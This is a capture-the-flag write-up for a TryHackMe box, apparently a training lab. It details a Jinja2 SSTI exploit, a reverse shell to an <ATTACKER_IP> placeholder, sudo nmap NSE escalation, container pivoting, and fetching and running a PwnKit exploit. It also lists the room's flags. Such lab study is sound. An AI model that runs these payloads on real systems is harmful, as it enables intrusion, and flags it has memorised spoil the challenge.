---
tags:
  - CTF
  - TryHackMe
  - writeup
  - ssti
  - jinja2
  - flask
  - werkzeug
  - lxd
  - containers
  - buffer-overflow
  - format-string
  - pwnkit
  - CVE-2021-4034
  - steganography
  - linux-privesc
  - pivoting
  - transposition-cipher
difficulty: Hard
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  minos: THM{499a89a2a064426921732e7d31bc08a}
  labyrinth: THM{6154ea526254375613650183962bf431}
  minotaur: THM{c307b8045208fac06b9faa90e68d2ad4}
  athens: THM{bb2af471e0aea04e982c2e5d0a6fa404}
---

# Theseus — TryHackMe

## Summary

Theseus is a hard-rated Linux box from the SuitGuy series, built around a Greek mythology narrative that gates progression through story clues. The target runs a Werkzeug/Python 2.7 web server on port 8080 with a Jinja2 Server-Side Template Injection vulnerability via a `?key=` query parameter. Initial access as `minos` leads to root on the Minos LXD container via sudo nmap. Internal network scanning reveals two additional LXD containers (Labyrinth and Athens). Credentials for Labyrinth are found in a story file, and credentials for Athens are hidden in a repaired JPEG image extracted from the Labyrinth container. The Labyrinth container contains a buffer overflow binary and a format string vulnerable binary, but the actual privilege escalation path is CVE-2021-4034 (PwnKit) against an unpatched pkexec SUID binary, granting root on Labyrinth and access to the final two flags.

---

## Flags

| Flag | Value |
|---|---|
| Minos | `THM{499a89a2a064426921732e7d31bc08a}` |
| Labyrinth | `THM{6154ea526254375613650183962bf431}` |
| Minotaur | `THM{c307b8045208fac06b9faa90e68d2ad4}` |
| Athens | `THM{bb2af471e0aea04e982c2e5d0a6fa404}` |

---

## Enumeration

```bash
nmap -sC -sV -p- <IP>
# Open ports: 22 (SSH - OpenSSH 7.6p1), 8080 (HTTP - Werkzeug 1.0.1 / Python 2.7.17)
```

Port 8080 serves a static page telling the story of Theseus and the Minotaur. The page includes a transposition cipher at the bottom and a JPEG image at `/static/Knossos.jpg`. Directory enumeration finds nothing beyond the static assets.

The cipher text decodes to: **"TO GET TO KING MINOS YOU MUST FIRST MAKE USE OF THE ?KEY"**, hinting at a `?key=` URL parameter.

Testing the parameter reveals it reflects user input:
```bash
curl -s "http://<IP>:8080/?key=test"
# Returns: test
```

---

## Step 1 — Jinja2 SSTI via ?key= Parameter

Testing for Server-Side Template Injection with URL-encoded Jinja2 syntax:
```bash
curl -s "http://<IP>:8080/?key=%7B%7B7*7%7D%7D"
# Returns: 49
```

Confirmed SSTI. Achieving RCE via the `cycler` object:
```bash
curl -s "http://<IP>:8080/?key=%7B%7Bcycler.__init__.__globals__.os.popen('id').read()%7D%7D"
# Returns: uid=1001(minos) gid=1001(minos) groups=1001(minos)
```

> [!tip] **Cycler Bypass for Jinja2 SSTI**
> When standard SSTI chains fail (config.__class__, ''.__class__.__mro__), the `cycler.__init__.__globals__.os.popen()` technique works on many Jinja2 versions without needing to enumerate subclass indices.

Reverse shell:
```bash
# Start listener
nc -lvnp 9001

# Fire SSTI reverse shell
curl -s "http://<IP>:8080/?key=%7B%7Bcycler.__init__.__globals__.os.popen('bash%20-c%20%22bash%20-i%20>%26%20/dev/tcp/<ATTACKER_IP>/9001%200>%261%22').read()%7D%7D"
```

Shell received as `minos` on container `Minos`.

---

## Step 2 — Root on Minos Container via sudo nmap

```bash
minos@Minos:~$ sudo -l
# (root) NOPASSWD: /usr/bin/nmap
```

Nmap 7.60 doesn't support `--interactive`, so use the NSE script method:
```bash
echo 'os.execute("/bin/bash")' > /tmp/root.nse
sudo nmap --script=/tmp/root.nse
```

```bash
root@Minos:~$ cat ~/Minos_Flag
THM{499a89a2a064426921732e7d31bc08a}
```

The `/root/dear_mr_SUID` file hints that nmap should be used for network reconnaissance, not just privilege escalation.

---

## Step 3 — Internal Network Discovery

The Minos container sits on an internal LXD network at `10.71.235.7/24`:
```bash
nmap -sn 10.71.235.0/24
# Minos.lxd    - 10.71.235.7   (current)
# Labyrinth.lxd - 10.71.235.159
# Athens.lxd    - 10.71.235.37
# Host          - 10.71.235.1
```

Port scanning reveals SSH (22) on all containers. Only Minos exposes port 8080.

---

## Step 4 — Pivoting to Labyrinth Container

The file `~/Crete_Shores` on Minos contains a story passage with credentials at the bottom:

```
Username: entrance
Password: Knossos
```

```bash
ssh entrance@10.71.235.159
# Password: Knossos
```

Access granted to the Labyrinth container as user `entrance`.

---

## Step 5 — Labyrinth Enumeration and Image Recovery

The Labyrinth container has three users: `entrance`, `minotaur`, and `ariadne`. Two flags exist:
- `/home/minotaur/Labyrinth_Flag` (owned by minotaur, unreadable)
- `/home/ariadne/Minotaur_Flag` (owned by ariadne, unreadable)

Key files discovered:
- `~/labyrinth` — ELF binary with buffer overflow (read() with 0x320 bytes into 0x1a0 buffer)
- `/home/minotaur/thread` — ELF binary with format string vulnerability (printf of user input) and hidden `ariadne()` function
- `/home/ariadne/ariadne` — 29KB binary file with zeroed-out header

The `ariadne` file is a JPEG with the first 10 bytes nulled. Repair by restoring the JFIF header:
```bash
cp /home/ariadne/ariadne /tmp/ariadne.jpg
python -c "
header = '\xff\xd8\xff\xe0\x00\x10\x4a\x46\x49\x46'
f = open('/tmp/ariadne.jpg', 'r+b')
f.write(header)
f.close()
"
```

Transfer via base64 through the Minos container to Kali (direct transfer isn't possible since Kali can't reach the internal network).

The repaired image contains two pictures: one of a woman on a shore labeled **"Shore"** and **"KingAegeus"** at the bottom. These are the SSH credentials for the Athens container.

---

## Step 6 — Athens Flag

```bash
ssh shore@10.71.235.37
# Password: KingAegeus
```

```bash
shore@Athens:~$ cat Athens_flag
THM{bb2af471e0aea04e982c2e5d0a6fa404}
```

---

## Step 7 — Root on Labyrinth via CVE-2021-4034 (PwnKit)

The Labyrinth container runs Ubuntu 18.04 with `/usr/bin/pkexec` as a SUID binary. This version is vulnerable to CVE-2021-4034 (PwnKit), a local privilege escalation in polkit's pkexec.

```bash
# On Kali - serve the exploit
cd ~/ctf/theseus && python3 -m http.server 8888

# On Labyrinth
cd /tmp
wget http://<ATTACKER_IP>:8888/PwnKit -O PwnKit
chmod +x PwnKit
./PwnKit
```

```bash
root@Labyrinth:~# cat /home/minotaur/Labyrinth_Flag
THM{6154ea526254375613650183962bf431}

root@Labyrinth:~# cat /home/ariadne/Minotaur_Flag
THM{c307b8045208fac06b9faa90e68d2ad4}
```

> [!important] **Check for Known CVEs Before Complex Exploitation**
> The Labyrinth container contained two custom binaries with exploitable vulnerabilities (buffer overflow and format string), both of which were rabbit holes. Neither binary was SUID or had elevated capabilities. The actual path to root was a well-known CVE against an unpatched system binary. Always run a basic CVE check against SUID binaries and system version before investing hours into complex exploitation chains.

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| Buffer overflow in `labyrinth` binary | Binary was not SUID; exploit only returned a shell as `entrance` (current user) |
| Format string GOT overwrite in `thread` binary | Binary was not SUID; even redirecting execution to `ariadne()` function would only read files as `entrance` |
| Steganography on Knossos.jpg | Neither steghide with manual passphrases nor stegseek with rockyou extracted data |
| Steganography on ariadne.jpg | stegseek with rockyou found nothing; manual passphrase attempts all failed |
| LXD devlxd socket escape from Minos | Guest API is read-only with minimal endpoints; cannot exec into other containers |
| ZFS mount from inside Minos container | Permission denied; containers cannot mount ZFS datasets even as root |
| SSTI on host (10.71.235.1:8080) | Port 8080 on the host forwards to Minos container; commands execute inside Minos, not on the host |
| SSH to minotaur/ariadne with guessed passwords | All attempts failed; users may only accept key-based auth |
| LXC exec from host via nmap NSE | lxc commands returned empty; likely LXD configuration issue or timing problem |

---

## Attack Chain Summary

```
Port 8080 Werkzeug → ?key= parameter
  → Jinja2 SSTI → cycler.__init__.__globals__.os.popen()
    → Reverse shell as minos on Minos container
      → sudo nmap NSE → root on Minos → Minos flag
        → nmap -sn 10.71.235.0/24 → discover Labyrinth + Athens containers
          → Crete_Shores file → entrance:Knossos → SSH to Labyrinth
            → Repair ariadne.jpg (nulled JFIF header) → shore:KingAegeus
              → SSH to Athens → Athens flag
            → CVE-2021-4034 PwnKit on pkexec SUID
              → root on Labyrinth → Labyrinth flag + Minotaur flag
```

---

## Key Concepts

**Server-Side Template Injection (SSTI) in Jinja2**
Flask applications using Jinja2 templating are vulnerable to SSTI when user input is rendered directly into templates without sanitization. The `{{7*7}}` test producing `49` confirms template evaluation. From there, Python's object hierarchy provides access to `os.popen()` for command execution. The `cycler` object is a built-in Jinja2 global that provides a reliable path to `os` without needing to enumerate subclass indices, making it a go-to for SSTI exploitation.

**LXD Container Pivoting**
LXD containers share a virtual network and can communicate freely. When one container is compromised, the internal network should be scanned for additional targets. Container hostnames and IPs are discoverable via ARP scanning or DNS. Each container is an independent Linux system with its own users, services, and attack surface. Story files and configuration data on one container often contain credentials for others.

**CVE-2021-4034 (PwnKit)**
A memory corruption vulnerability in polkit's pkexec allows any unprivileged local user to gain root. The vulnerability exists because pkexec doesn't properly handle the case when argc is 0, leading to out-of-bounds read/write on the stack. It affects virtually all Linux distributions that ship polkit, and pkexec being SUID root means the exploit runs with elevated privileges. The fix is to update polkit, but many legacy systems remain unpatched.

**JPEG Header Repair**
JPEG files begin with the magic bytes `FF D8 FF E0` followed by the JFIF marker. When these bytes are zeroed out, the file becomes unrecognizable to standard tools. Examining the hex dump reveals characteristic JPEG structures (quantization tables at `FFDB`, Huffman tables at `FFC4`) that identify the file type. Restoring the 10-byte JFIF header makes the file viewable again. This is a common CTF technique for hiding images in plain sight.

**Nmap NSE Privilege Escalation**
When nmap can be run via sudo without password, the Nmap Scripting Engine (NSE) provides code execution. Writing a Lua script with `os.execute()` and running it via `sudo nmap --script=` executes commands as root. Older versions of nmap supported `--interactive` mode for direct shell access, but this was removed in later versions. The NSE method works on all versions.

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning, service enumeration, internal network discovery, and NSE privesc |
| `curl` | SSTI payload delivery and command execution via URL parameters |
| `gobuster` | Directory brute-forcing on HTTP (nothing found) |
| `steghide` | Steganography extraction attempts (dead end) |
| `stegseek` | Steghide passphrase brute-forcing (dead end) |
| `gdb` | Buffer overflow debugging and offset verification |
| `objdump` | Binary disassembly and GOT analysis |
| `PwnKit` | CVE-2021-4034 exploit for pkexec privilege escalation |
| `python` | JPEG header repair, exploit payload generation |
| `xxd` | Hex dump for file header analysis |

---

## Lessons Learned

1. **Check for known CVEs before building complex exploit chains.** Hours were spent analyzing a buffer overflow and format string vulnerability in custom binaries, attempting LXD socket escapes, and trying ZFS mounts. None of these worked because neither binary was SUID. Meanwhile, an unpatched pkexec sat in the SUID binary list the entire time. A quick cross-reference of SUID binaries against known CVEs (especially PwnKit for pkexec on pre-2022 systems) should be standard procedure before diving into binary exploitation.

2. **Verify where your commands actually execute in containerized environments.** Significant time was spent sending commands to `10.71.235.1:8080` believing they ran on the host, when in fact port 8080 was forwarded to the Minos container. All "host" commands were executing inside Minos. Always verify execution context with `hostname`, `cat /proc/1/cgroup`, or checking IP addresses before assuming you've escaped a container.

3. **Story-driven CTFs gate progression through narrative clues.** Every credential in this room was embedded in a story file or image, not in config files or databases. Reading the story text carefully and examining all files, including repairing corrupted ones, is essential. The transposition cipher on the landing page, the credentials in Crete_Shores, and the labels on the repaired JPEG image all followed the mythological narrative.

4. **Binary analysis without context is wasted effort.** The `labyrinth` and `thread` binaries were fully reverse-engineered, including exact buffer offsets, format string positioning, and GOT addresses. But without SUID or elevated capabilities, exploiting them only returned the current user's shell. Always check file ownership, SUID bit, and capabilities before investing time in exploitation.

5. **Multi-hop file transfers require planning in segmented networks.** The internal LXD network was unreachable from Kali. Transferring files (like the repaired JPEG) required base64 encoding through the Minos container as a relay. Having a reliable multi-hop transfer method ready saves time in pivoting scenarios.

---

*TryHackMe — Theseus | Pwned*
